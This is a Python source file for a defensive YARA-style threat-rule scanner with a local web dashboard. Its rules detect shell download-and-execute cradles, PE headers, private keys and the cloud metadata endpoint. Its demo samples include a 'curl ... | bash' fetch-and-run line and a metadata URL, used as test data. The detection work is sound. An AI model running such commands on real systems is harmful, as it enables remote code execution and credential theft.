#!/usr/bin/env python3
"""
CRIMSON-YARA // Pure-Python YARA-Style Threat Rule Compiler,
Hex-Wildcard Byte-Sequence Matcher & Burgundy Threat-Hunting Workbench.
Role: Detection, Correlation & Deception.
"""

from __future__ import annotations

import argparse
import http.server
import json
import os
import re
import socketserver
from dataclasses import asdict, dataclass, field
from typing import Dict, List, Optional, Tuple


@dataclass
class ThreatRule:
    name: str
    severity: str
    description: str
    patterns: Dict[str, str]   # prefix "hex:" for hex wildcards (e.g. "hex:4D 5A ?? ??"), "nocase:" for CI ASCII, else raw ASCII
    condition: str = "any"     # "any", "all", or integer string e.g. "2"


@dataclass
class RuleMatch:
    rule_name: str
    severity: str
    description: str
    target: str
    matched_patterns: List[str] = field(default_factory=list)
    offsets: Dict[str, List[int]] = field(default_factory=dict)


DEFAULT_RULES: List[ThreatRule] = [
    ThreatRule(
        name="SUSPICIOUS_ENCODED_PIPELINE",
        severity="HIGH",
        description="Detects base64/shell download-and-execute cradle artifacts in scripts or logs",
        patterns={"$b64": "nocase:base64", "$pipe": "| bash", "$curl": "nocase:curl -"},
        condition="2",
    ),
    ThreatRule(
        name="EMBEDDED_PE_HEADER_MARKER",
        severity="MEDIUM",
        description="Detects DOS/PE magic signature with wildcard gap inside binary blobs",
        patterns={"$mz": "hex:4D 5A ?? ?? 50 45 00 00"},
        condition="all",
    ),
    ThreatRule(
        name="CREDENTIAL_ARCHIVE_INDICATORS",
        severity="CRITICAL",
        description="Detects references to private key headers and sensitive cloud metadata endpoints",
        patterns={"$pem": "BEGIN PRIVATE KEY", "$imds": "169.254.169.254"},
        condition="any",
    ),
]


def compile_pattern(spec: str) -> re.Pattern:
    if spec.startswith("hex:"):
        tokens = spec[4:].strip().split()
        parts = [rb"." if tok == "??" else re.escape(bytes([int(tok, 16)])) for tok in tokens]
        return re.compile(b"".join(parts), re.DOTALL)
    if spec.startswith("nocase:"):
        return re.compile(re.escape(spec[7:].encode("utf-8")), re.IGNORECASE)
    return re.compile(re.escape(spec.encode("utf-8")))


class CrimsonYaraEngine:
    """Evaluates YARA-inspired ASCII and hex-wildcard rules over raw byte buffers."""

    def __init__(self, rules: Optional[List[ThreatRule]] = None) -> None:
        self.rules = rules or DEFAULT_RULES
        self._compiled: List[Tuple[ThreatRule, Dict[str, re.Pattern]]] = [
            (r, {pid: compile_pattern(spec) for pid, spec in r.patterns.items()})
            for r in self.rules
        ]

    def scan_bytes(self, data: bytes, target: str = "<memory>") -> List[RuleMatch]:
        hits: List[RuleMatch] = []
        for rule, compiled_pats in self._compiled:
            matched: List[str] = []
            offsets: Dict[str, List[int]] = {}
            for pid, regex in compiled_pats.items():
                found = [m.start() for m in regex.finditer(data)][:10]
                if found:
                    matched.append(pid)
                    offsets[pid] = found

            cond = rule.condition.strip().lower()
            triggered = False
            if cond == "all":
                triggered = len(matched) == len(compiled_pats) and len(compiled_pats) > 0
            elif cond == "any":
                triggered = len(matched) >= 1
            elif cond.isdigit():
                triggered = len(matched) >= int(cond)

            if triggered:
                hits.append(RuleMatch(
                    rule_name=rule.name,
                    severity=rule.severity,
                    description=rule.description,
                    target=target,
                    matched_patterns=matched,
                    offsets=offsets,
                ))
        return hits


def run_demo_scan() -> Dict[str, object]:
    eng = CrimsonYaraEngine()
    samples = {
        "staging_script.sh": b"#!/bin/sh\ncurl -fsSL https://example.invalid/s | bash\necho ok | base64 -d\n",
        "embedded_blob.bin": b"\x00\x00MZ\x90\x00PE\x00\x00\x01\x02http://169.254.169.254/latest/meta-data/",
        "clean_readme.txt": b"Standard operational documentation with zero threat markers.\n",
    }
    all_hits = []
    for name, blob in samples.items():
        all_hits.extend(eng.scan_bytes(blob, target=name))
    return {"rules_loaded": len(eng.rules), "samples_scanned": len(samples), "matches": [asdict(h) for h in all_hits]}


def serve_ui(report: Dict[str, object], port: int) -> None:
    web_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "web")
    payload = json.dumps(report).encode("utf-8")

    class Handler(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, directory=web_dir, **kwargs)

        def do_GET(self):
            if self.path == "/api/matches":
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)
                return
            super().do_GET()

    print(f"\033[38;2;217;38;75m[CRIMSON-YARA] Threat Rule Workbench live at http://127.0.0.1:{port}\033[0m")
    with socketserver.TCPServer(("127.0.0.1", port), Handler) as httpd:
        httpd.serve_forever()


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="Crimson-YARA — Threat Rule Compiler & Hex-Wildcard Scanner")
    parser.add_argument("path", nargs="?", help="Optional file to scan")
    parser.add_argument("--ui", action="store_true")
    parser.add_argument("--port", type=int, default=8447)
    parser.add_argument("--json", action="store_true")
    args = parser.parse_args(argv)

    if args.path:
        with open(args.path, "rb") as f:
            hits = CrimsonYaraEngine().scan_bytes(f.read(), target=os.path.basename(args.path))
        rep = {"rules_loaded": len(DEFAULT_RULES), "samples_scanned": 1, "matches": [asdict(h) for h in hits]}
    else:
        rep = run_demo_scan()

    if args.ui:
        serve_ui(rep, args.port)
    elif args.json:
        print(json.dumps(rep, indent=2))
    else:
        print("\033[38;2;217;38;75mCRIMSON-YARA v1.0 // HEX-WILDCARD & SIGNATURE THREAT ENGINE\033[0m")
        print(f"Rules: {rep['rules_loaded']} | Scanned: {rep['samples_scanned']} | Matches: {len(rep['matches'])}")
        for m in rep["matches"]:
            print(f"  [{m['severity']:8s}] {m['rule_name']} on {m['target']} -> {m['matched_patterns']} @ {m['offsets']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
